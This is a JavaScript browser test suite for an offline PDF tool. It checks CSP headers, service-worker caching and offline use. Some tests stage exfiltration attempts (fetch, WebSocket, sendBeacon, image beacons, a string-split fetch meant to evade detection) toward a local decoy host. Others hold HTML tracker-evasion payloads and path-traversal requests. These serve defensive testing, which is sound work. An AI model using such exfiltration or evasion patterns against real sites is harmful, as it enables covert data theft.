// El bloqueo y el uso sin internet en un Chrome de verdad. Pide dist/ ya construido.
// Las pruebas van en orden: cada una parte de como dejó el navegador la anterior.
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import { once } from 'node:events';
import { appendFileSync, cpSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createInterface } from 'node:readline';
import { after, before, test } from 'node:test';
import { prologoSw, RAIZ } from '../herramientas/comun.mjs';
import { abrirChrome } from './chrome.mjs';
import { pdfDePaginas } from './telefono/pdf.mjs';

const { ligas } = JSON.parse(readFileSync(join(RAIZ, 'permitido.json'), 'utf8'));
const carpeta = mkdtempSync(join(tmpdir(), 'pdfpaisa-sitio-'));
const pedidos = [];
const llegados = [];
let servidor;
let direccion;
let ajeno;
let otroSitio;
let chrome;
let pestana;

// Igual que construir.mjs: la lista del service worker sale de lo que hay en la carpeta.
const publicar = () =>
  writeFileSync(
    join(carpeta, 'sw.js'),
    prologoSw(carpeta) + readFileSync(join(RAIZ, 'web', 'sw.js'), 'utf8'),
  );

before(async () => {
  cpSync(join(RAIZ, 'dist'), carpeta, { recursive: true });
  cpSync(join(RAIZ, 'pruebas', 'telefono'), carpeta, { recursive: true });
  publicar();

  servidor = spawn(process.execPath, [join(RAIZ, 'herramientas', 'servir.mjs'), carpeta], {
    stdio: ['ignore', 'pipe', 'inherit'],
  });
  const lineas = createInterface({ input: servidor.stdout });
  [direccion] = await once(lineas, 'line');
  lineas.on('line', (linea) => pedidos.push(linea));

  ajeno = createServer((pedido, respuesta) => {
    llegados.push(pedido.url);
    respuesta.writeHead(204, { 'access-control-allow-origin': '*' }).end();
  });
  ajeno.on('upgrade', (pedido, enchufe) => {
    llegados.push(pedido.url);
    enchufe.destroy();
  });
  ajeno.listen(0, '127.0.0.1');
  await once(ajeno, 'listening');
  otroSitio = `127.0.0.1:${ajeno.address().port}`;
  chrome = await abrirChrome();
});

after(async () => {
  await chrome?.cerrar();
  servidor?.kill();
  ajeno?.close();
  rmSync(carpeta, { recursive: true, force: true });
});

const hasta = (condicion) => `new Promise((listo) => {
  const mirar = () => { if (${condicion}) { observador.disconnect(); listo(true); } };
  const observador = new MutationObserver(mirar);
  observador.observe(document, { subtree: true, childList: true, characterData: true });
  mirar();
})`;

const CONTROLADA = `navigator.serviceWorker.ready.then(() => navigator.serviceWorker.controller
  ?? new Promise((listo) => navigator.serviceWorker.addEventListener('controllerchange', listo)))
  .then(() => true)`;

// Cuenta y dibuja un PDF de dos páginas con un worker nuevo, como lo haría la mesa.
const USAR_MOTOR = `new Promise((listo, fallar) => {
  const motor = new Worker('motor.mjs', { type: 'module' });
  const bytes = new Uint8Array([${pdfDePaginas([[612, 792], [612, 792]])}]);
  const respuestas = [];
  motor.onerror = () => fallar(new Error('el worker no arrancó'));
  motor.onmessage = ({ data }) => {
    respuestas.push(data);
    if (respuestas.length < 2) return;
    motor.terminate();
    const [cuenta, dibujo] = respuestas;
    listo([cuenta.paginas, dibujo.ancho, dibujo.alto, dibujo.imagen?.length]);
  };
  motor.postMessage({ id: 1, accion: 'contar', bytes });
  motor.postMessage({ id: 2, accion: 'dibujar', bytes, pagina: 2, ancho: 100 });
})`;
const MOTOR_BIEN = [2, 100, 129, 100 * 129 * 4];

const encabezados = async (ruta) => Object.fromEntries((await fetch(new URL(ruta, direccion))).headers);

test('el servidor pone los encabezados como Cloudflare y no entrega _headers', async () => {
  const pagina = await encabezados('/');
  assert.match(pagina['content-security-policy'], /connect-src 'none'.*frame-ancestors 'none'$/);
  assert.equal(pagina['referrer-policy'], 'no-referrer');
  assert.equal(pagina['x-content-type-options'], 'nosniff');
  assert.match(pagina['cache-control'], /no-transform/);

  const guardian = await encabezados('/sw.js');
  assert.equal(guardian['content-security-policy'], "default-src 'none'; connect-src 'self'");
  assert.equal(guardian['x-content-type-options'], 'nosniff');

  for (const ruta of ['/_headers', '/..%2fpermitido.json', '/..%5c..%5cpermitido.json', '/no-hay']) {
    assert.equal((await fetch(new URL(ruta, direccion))).status, 404, ruta);
  }
});

test('cada página tiene una sola dirección, como en Cloudflare', async () => {
  const pedir = async (ruta) => {
    const { status, headers } = await fetch(new URL(ruta, direccion), { redirect: 'manual' });
    return [status, headers.get('location')];
  };
  for (const [ruta, destino] of [
    ['/index.html', '/'],
    ['/index', '/'],
    ['/index.html?a=1', '/?a=1'],
    ['/%69ndex.html', '/'],
    ['/telefono.html', '/telefono'],
    ['/telefono/', '/telefono'],
    ['/telefono/index.html', '/telefono'],
    ['/app%2Emjs', '/app.mjs'],
  ]) {
    assert.deepEqual(await pedir(ruta), [307, destino], ruta);
  }
  for (const ruta of ['/', '/?a=1', '/telefono', '/app.mjs', '/sw.js']) {
    assert.deepEqual(await pedir(ruta), [200, null], ruta);
  }
  for (const ruta of ['/no-hay', '/no-hay.html', '/INDEX.html', '/app.mjs/', '/app']) {
    assert.deepEqual(await pedir(ruta), [404, null], ruta);
  }
});

test('la página arranca sin errores y queda guardada', async () => {
  pestana = await chrome.abrirPagina();
  await pestana.navegar(direccion);
  await pestana.evaluar(CONTROLADA);
  assert.deepEqual(await pestana.evaluar(USAR_MOTOR), MOTOR_BIEN);
  assert.equal(await pestana.evaluar(`document.querySelector('[role=alert]')`), null);
  assert.match(await pestana.evaluar('document.body.innerText'), /No terceros[^]*Fusionar[^]*Abrir PDF/);
  assert.deepEqual(pestana.errores, []);
});

const directivas = (avisos) => [...new Set(avisos)].map((aviso) => aviso.split(' ')[0]).sort();

test('ningún envío sale, ni desde la página ni desde el worker', async () => {
  const comunes = `
    await fetch('/robo?d=1').catch(() => {});
    await fetch('http://${otroSitio}/robo?d=2').catch(() => {});
    new WebSocket('ws://${otroSitio}/robo?d=3');
    await import('http://${otroSitio}/robo.mjs').catch(() => {});`;
  const bloqueos = `const vistos = [];
    addEventListener('securitypolicyviolation', (e) => vistos.push(e.effectiveDirective + ' ' + e.blockedURI));`;
  const enPagina = await pestana.evaluar(`(async () => {
    ${bloqueos}
    ${comunes}
    navigator.sendBeacon('/robo?d=4', 'x');
    navigator.sendBeacon('http://${otroSitio}/robo?d=5', 'x');
    new Image().src = '/robo?d=6';
    new Image().src = 'http://${otroSitio}/robo?d=7';
    await new Promise((listo) => setTimeout(listo, 1000));
    return vistos;
  })()`);
  // En la página avisan dos políticas, la del encabezado y la del <meta>.
  assert.deepEqual(directivas(enPagina), [
    'connect-src', 'connect-src', 'connect-src', 'connect-src', 'connect-src',
    'img-src', 'img-src', 'script-src-elem',
  ], String(enPagina));

  await pestana.evaluar(`new Promise((listo) => {
    globalThis.motor = new Worker('motor.mjs', { type: 'module' });
    motor.onmessage = () => listo(true);
    motor.postMessage({ id: 1, accion: 'contar', bytes: new Uint8Array() });
  })`);
  const enWorker = await pestana.evaluar(
    `(async () => {
      ${bloqueos}
      ${comunes}
      await new Promise((listo) => setTimeout(listo, 1000));
      return vistos;
    })()`,
    pestana.trabajadores.at(-1),
  );
  assert.deepEqual(directivas(enWorker), [
    'connect-src', 'connect-src', 'connect-src', 'script-src-elem',
  ], String(enWorker));
  await pestana.evaluar('motor.terminate()');

  assert.deepEqual(llegados, []);
  assert.deepEqual(pedidos.filter((linea) => linea.includes('robo')), []);
});

test('una llamada con el nombre partido, que verificar no ve, tampoco sale', async () => {
  const partida = `(async () => {
    const vistos = [];
    addEventListener('securitypolicyviolation', (e) => vistos.push(e.effectiveDirective));
    const { ['fe' + 'tch']: pedir } = globalThis;
    await pedir('ht' + 'tp://${otroSitio}/robo?d=8').catch(() => vistos.push('falló'));
    await new Promise((listo) => setTimeout(listo, 200));
    return [...new Set(vistos)].sort();
  })()`;
  assert.deepEqual(await pestana.evaluar(partida), ['connect-src', 'falló']);
  assert.deepEqual(llegados, []);
});

// Los sitios a los que lleva cada elemento, ya resueltos por el navegador. Se mira todo atributo y
// cada trozo suyo: lo que no es una dirección se resuelve dentro de la misma página.
const sitiosDe = (documento) => `[...${documento}.querySelectorAll('*')]
  .flatMap((elemento) => [...elemento.attributes])
  .flatMap(({ value }) => [value, ...value.split(/[\\s,;=]+/)])
  .filter((trozo) => URL.canParse(trozo, location.href))
  .map((trozo) => new URL(trozo, location.href).hostname)
  .filter((sitio) => sitio && sitio !== location.hostname)`;

test('ningún elemento lleva a un sitio que no esté en las ligas permitidas', async () => {
  const ajenos = async (documento) =>
    (await pestana.evaluar(sitiosDe(documento))).filter((sitio) => !ligas.includes(sitio));
  assert.deepEqual(await ajenos('document'), []);

  const trampas = [
    '<a href="https&#58;//rastreador.example/x">x</a>',
    '<a href="https:\\\\rastreador.example\\x">x</a>',
    '<a href="//rastreador.example">x</a>',
    '<a href="#" ping="/x https://rastreador.example/x">x</a>',
    '<img srcset="x.png 1x, https://rastreador.example/x 2x">',
    '<svg><use xlink:href="ht&#10;tps://rastreador.example/x"/></svg>',
    '<meta http-equiv="refresh" content="0;url=https://rastreador.example/x">',
  ];
  for (const trampa of trampas) {
    const aparte = `new DOMParser().parseFromString(${JSON.stringify(trampa)}, 'text/html')`;
    assert.ok((await ajenos(aparte)).includes('rastreador.example'), trampa);
  }
});

test('no queda cookie, almacenamiento ni PDF guardado', async () => {
  const guardado = await pestana.evaluar(`(async () => {
    const rutas = [];
    for (const nombre of await caches.keys()) {
      for (const pedido of await (await caches.open(nombre)).keys()) {
        rutas.push(new URL(pedido.url).pathname);
      }
    }
    const bases = await indexedDB.databases();
    return [document.cookie, localStorage.length, sessionStorage.length, bases.length, rutas.sort()];
  })()`);
  assert.deepEqual(guardado, ['', 0, 0, 0, [
    '/', '/app.mjs', '/armar.mjs', '/dibujar.mjs', '/letra/OFL.txt', '/letra/sansita-400.woff2',
    '/letra/sansita-700.woff2', '/letra/sansita-900.woff2',
    '/mesa.css', '/mesa/documento.mjs', '/mesa/entrada.mjs', '/mesa/pedidos.mjs', '/mesa/salida.mjs',
    '/motor.mjs', '/pantalla/avisos.mjs', '/pantalla/campos.mjs', '/pantalla/descarga.mjs',
    '/pantalla/hojas.mjs', '/pantalla/panel.mjs',
    '/pdf.mjs', '/telefono', '/telefono.mjs',
  ]]);
});

test('sin Uint8Array.fromBase64 el worker usa atob', async () => {
  const sinFromBase64 = await chrome.abrirPagina({
    antesDelWorker: 'delete Uint8Array.fromBase64',
  });
  await sinFromBase64.navegar(direccion);
  assert.deepEqual(await sinFromBase64.evaluar(USAR_MOTOR), MOTOR_BIEN);
  await sinFromBase64.cerrar();
});

test('si el motor no compila, la página lo dice en palabras claras', async () => {
  const vieja = await chrome.abrirPagina({
    antesDelWorker: `WebAssembly.compile = async () => { throw new WebAssembly.CompileError('x'); }`,
  });
  await vieja.navegar(direccion);
  await vieja.evaluar(hasta(`document.querySelector('.nota')`));
  assert.match(
    await vieja.evaluar(`document.querySelector('.nota h2').textContent`),
    /Este navegador no puede abrir PDF Paisa/,
  );
  await vieja.cerrar();
});

test('la página de diagnóstico corre sola y pasa', async () => {
  const diagnostico = await chrome.abrirPagina();
  await diagnostico.navegar(`${direccion}telefono.html`);
  await diagnostico.evaluar(hasta(`document.body.textContent.includes('memoria: 100 MB, bien')`));
  revisarDiagnostico(await diagnostico.evaluar('document.body.innerText'));
  await diagnostico.cerrar();
});

function revisarDiagnostico(informe) {
  assert.doesNotMatch(informe, /FALLA|SIN BLOQUEAR/);
  assert.equal(informe.match(/: bloqueado/g)?.length, 4, informe);
  for (const esperado of [
    'PDF incluido: 2 páginas; la 1 dibujada a 300 x 388',
    'cookies: ninguna',
    'localStorage 0, sessionStorage 0, IndexedDB 0',
    'service worker: listo',
  ]) {
    assert.ok(informe.includes(esperado), `falta «${esperado}» en:\n${informe}`);
  }
}

const texto = () => pestana.evaluar('document.body.innerText');
const cachés = () => pestana.evaluar('caches.keys()');

const ENTRADAS = ['', 'index.html', 'index', 'index.html?a=1#b', '?a=1', '#b'];

// Abre cada entrada y exige que el HTML y la aplicación sean de la misma versión.
async function todasAbren(html, aplicacion) {
  for (const entrada of ENTRADAS) {
    await pestana.navegar('about:blank');
    await pestana.navegar(direccion + entrada);
    assert.match(await texto(), html, `/${entrada}`);
    assert.equal(await pestana.evaluar('document.body.dataset.version'), aplicacion, `/${entrada}`);
    assert.equal(
      await pestana.evaluar('location.href'),
      direccion + entrada.replace(/^index(\.html)?/, ''),
    );
    // Si se deja la página con un worker a medio arrancar, Chrome lo deja vivo y la versión
    // vieja no suelta.
    assert.deepEqual(await pestana.evaluar(USAR_MOTOR), MOTOR_BIEN, `/${entrada}`);
  }
}

test('una versión nueva espera y no se mezcla con la abierta', async () => {
  const [anterior] = await cachés();
  writeFileSync(
    join(carpeta, 'index.html'),
    readFileSync(join(carpeta, 'index.html'), 'utf8').replace('Abrir PDF', 'Versión dos'),
  );
  appendFileSync(join(carpeta, 'app.mjs'), "document.body.dataset.version = 'dos';\n");
  publicar();
  await pestana.recargar();
  await pestana.evaluar(`(async () => {
    const registro = await navigator.serviceWorker.ready;
    await registro.update();
    const nuevo = registro.installing;
    if (nuevo) await new Promise((listo) => nuevo.addEventListener('statechange', listo));
    return Boolean(registro.waiting);
  })()`);
  assert.equal((await cachés()).length, 2);
  await todasAbren(/Abrir PDF/, undefined);

  // La pestaña nueva se navega hasta que la anterior soltó el service worker.
  const nueva = await chrome.abrirPagina();
  const { activada } = await nueva.vigilarRelevo(direccion);
  await pestana.cerrar();
  await activada;
  pestana = nueva;
  await pestana.navegar(direccion);
  await pestana.evaluar(CONTROLADA);
  await todasAbren(/Versión dos/, 'dos');
  const nuevas = await cachés();
  assert.equal(nuevas.length, 1);
  assert.notEqual(nuevas[0], anterior);
});

test('un archivo que no coincide con su huella no se guarda', async () => {
  const [buena] = await cachés();
  writeFileSync(
    join(carpeta, 'index.html'),
    readFileSync(join(carpeta, 'index.html'), 'utf8').replace('Versión dos', 'Versión tres'),
  );
  publicar();
  writeFileSync(join(carpeta, 'app.mjs'), '// otra versión a medio publicar\n');
  const estado = await pestana.evaluar(`(async () => {
    const registro = await navigator.serviceWorker.ready;
    const encontrado = new Promise((listo) => registro.addEventListener('updatefound', listo));
    await registro.update();
    await encontrado;
    const nuevo = registro.installing;
    await new Promise((listo) => nuevo.addEventListener('statechange', listo));
    return nuevo.state;
  })()`);
  assert.equal(estado, 'redundant');
  await pestana.recargar();
  assert.match(await texto(), /Versión dos/);
  assert.ok((await cachés()).includes(buena));
});

test('abre y funciona con el servidor apagado', async () => {
  const salida = once(servidor, 'exit');
  servidor.kill();
  await salida;
  await assert.rejects(fetch(direccion));

  await todasAbren(/Versión dos/, 'dos');
  assert.equal(await pestana.evaluar(`document.querySelector('[role=alert]')`), null);
  assert.deepEqual(await pestana.evaluar(USAR_MOTOR), MOTOR_BIEN);

  await pestana.navegar(`${direccion}telefono.html`);
  await pestana.evaluar(hasta(`document.body.textContent.includes('memoria: 100 MB, bien')`));
  const informe = await texto();
  assert.match(informe, /esta carga salió del service worker: sí/);
  revisarDiagnostico(informe);
});
